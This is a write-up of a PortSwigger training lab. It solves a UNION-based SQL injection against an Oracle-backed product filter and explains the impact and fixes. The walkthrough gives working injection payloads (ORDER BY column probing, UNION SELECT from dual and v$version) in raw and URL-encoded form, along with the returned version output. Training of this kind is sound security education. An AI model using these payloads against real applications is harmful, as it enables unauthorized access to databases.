# Lab 03: SQL Injection — Querying the Database Type and Version on Oracle

| Field | Details |
|---|---|
| Platform | PortSwigger Web Security Academy |
| Difficulty | Practitioner |
| Vulnerability | SQL Injection |
| Database | Oracle |
| Status | Solved |
| Official Lab | [Querying the database type and version on Oracle](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-oracle) |

## 1. Objective

The objective was to exploit an SQL injection vulnerability in the product category filter to retrieve the database type and version.

The application used an Oracle database. The task was to retrieve the version information from the database and display it in the application's response.

## 2. Vulnerability Concept

SQL injection occurs when an application incorporates user-controlled input into an SQL query without properly handling that input.

An attacker may manipulate the query's structure to access information beyond what the application intended to expose.

In this lab, the vulnerable parameter was `category`.

The investigation used:

- `ORDER BY` to determine the number of columns.
- `UNION SELECT` to append a second query.
- Oracle's `DUAL` table to test a UNION query.
- Oracle's `v$version` view to retrieve database version information.

## 3. Initial Observation

I intercepted the request using Burp Suite and identified the category parameter.

**Baseline request:**

```http
GET /filter?category=Lifestyle HTTP/2
```

**Observation:**

- HTTP response: `200 OK`
- The application displayed Lifestyle products.
- The lab was initially marked as not solved.

This established the parameter to investigate.

## 4. Methodology and Testing

### Step 1: Determine the number of columns

I used `ORDER BY` to identify how many columns the original query returned.

**Test 1:**

```sql
Lifestyle' ORDER BY 1--
```

Result: HTTP 200 OK.

**Test 2:**

```sql
Lifestyle' ORDER BY 2--
```

Result: HTTP 200 OK.

**Test 3:**

```sql
Lifestyle' ORDER BY 3--
```

Result: HTTP 500 Internal Server Error.

**Conclusion:**

The first two tests succeeded, while the third produced an error. This indicated that the original query returned exactly two columns.

### Step 2: Test the UNION query

After identifying the column count, I tested whether the application accepted a UNION-based SQL injection.

**Payload:**

```sql
Lifestyle' UNION SELECT NULL,NULL FROM dual--
```

**URL-encoded payload:**

```text
Lifestyle%27%20UNION%20SELECT%20NULL%2CNULL%20FROM%20dual--
```

**Result:**

- HTTP 200 OK.
- The response included an additional empty table row.
- The UNION query was accepted.

**Why this worked:**

A UNION query combines the results of two SELECT statements. Both SELECT statements must return the same number of columns, with compatible data types in corresponding positions.

I used two `NULL` values because the original query returned two columns.

Oracle's `DUAL` table is a special one-row table that allows SELECT expressions to be evaluated without querying an ordinary application table.

### Step 3: Retrieve the Oracle database version

With the UNION query confirmed, I used Oracle's `v$version` view to retrieve version information.

**Payload:**

```sql
Lifestyle' UNION SELECT banner,NULL FROM v$version--
```

**URL-encoded payload:**

```text
Lifestyle%27%20UNION%20SELECT%20banner%2CNULL%20FROM%20v%24version--
```

**Explanation:**

- `UNION SELECT`: Appends another SELECT statement to the original query.
- `banner`: Selects the database version information.
- `v$version`: Oracle system view containing database version details.
- `NULL`: Supplies the second column required by the original query.
- `--`: Comments out the remaining part of the original SQL statement.

## 5. Results and Evidence

The application returned the following database version information:

```text
CORE 11.2.0.2.0 Production

NLSRTL Version 11.2.0.2.0 - Production

Oracle Database 11g Express Edition Release 11.2.0.2.0 - 64bit Production

PL/SQL Release 11.2.0.2.0 - Production

TNS for Linux: Version 11.2.0.2.0 - Production
```

The lab subsequently displayed the **Congratulations, you solved the lab!** confirmation.

## 6. Challenges and Lessons Learned

### Key lessons

1. `ORDER BY` can help determine the number of columns in an injectable query.
2. A UNION-based injection requires both SELECT statements to return the same number of columns.
3. Oracle uses `DUAL` when evaluating SELECT expressions without an ordinary table.
4. Oracle exposes database version information through the `v$version` view.
5. The `banner` column contains version information that can be retrieved through an injectable query.

### Important distinction

`ORDER BY` and `UNION SELECT` serve different purposes:

- `ORDER BY` helped identify the number of columns.
- `UNION SELECT` allowed me to retrieve information from another database view.

## 7. Security Impact

An attacker who successfully exploits this vulnerability may obtain information about the database platform and version.

This information can help an attacker understand the application's backend technology and identify potential weaknesses associated with the database environment.

Depending on the permissions of the database account and the application's query structure, SQL injection may expose more sensitive information.

## 8. Recommended Remediation

Developers should:

1. Use parameterized queries or prepared statements instead of constructing SQL queries through string concatenation.
2. Avoid directly inserting user-controlled input into SQL statements.
3. Apply least-privilege permissions to database accounts.
4. Restrict access to sensitive database views and metadata where appropriate.
5. Implement server-side input validation as an additional security measure.
6. Avoid exposing detailed database errors to application users.

## 9. References

- [PortSwigger: SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PortSwigger: UNION Attacks](https://portswigger.net/web-security/sql-injection/union-attacks)
- [PortSwigger: Examining the Database](https://portswigger.net/web-security/sql-injection/examining-the-database)
- [Oracle Database Documentation](https://docs.oracle.com/en/database/)
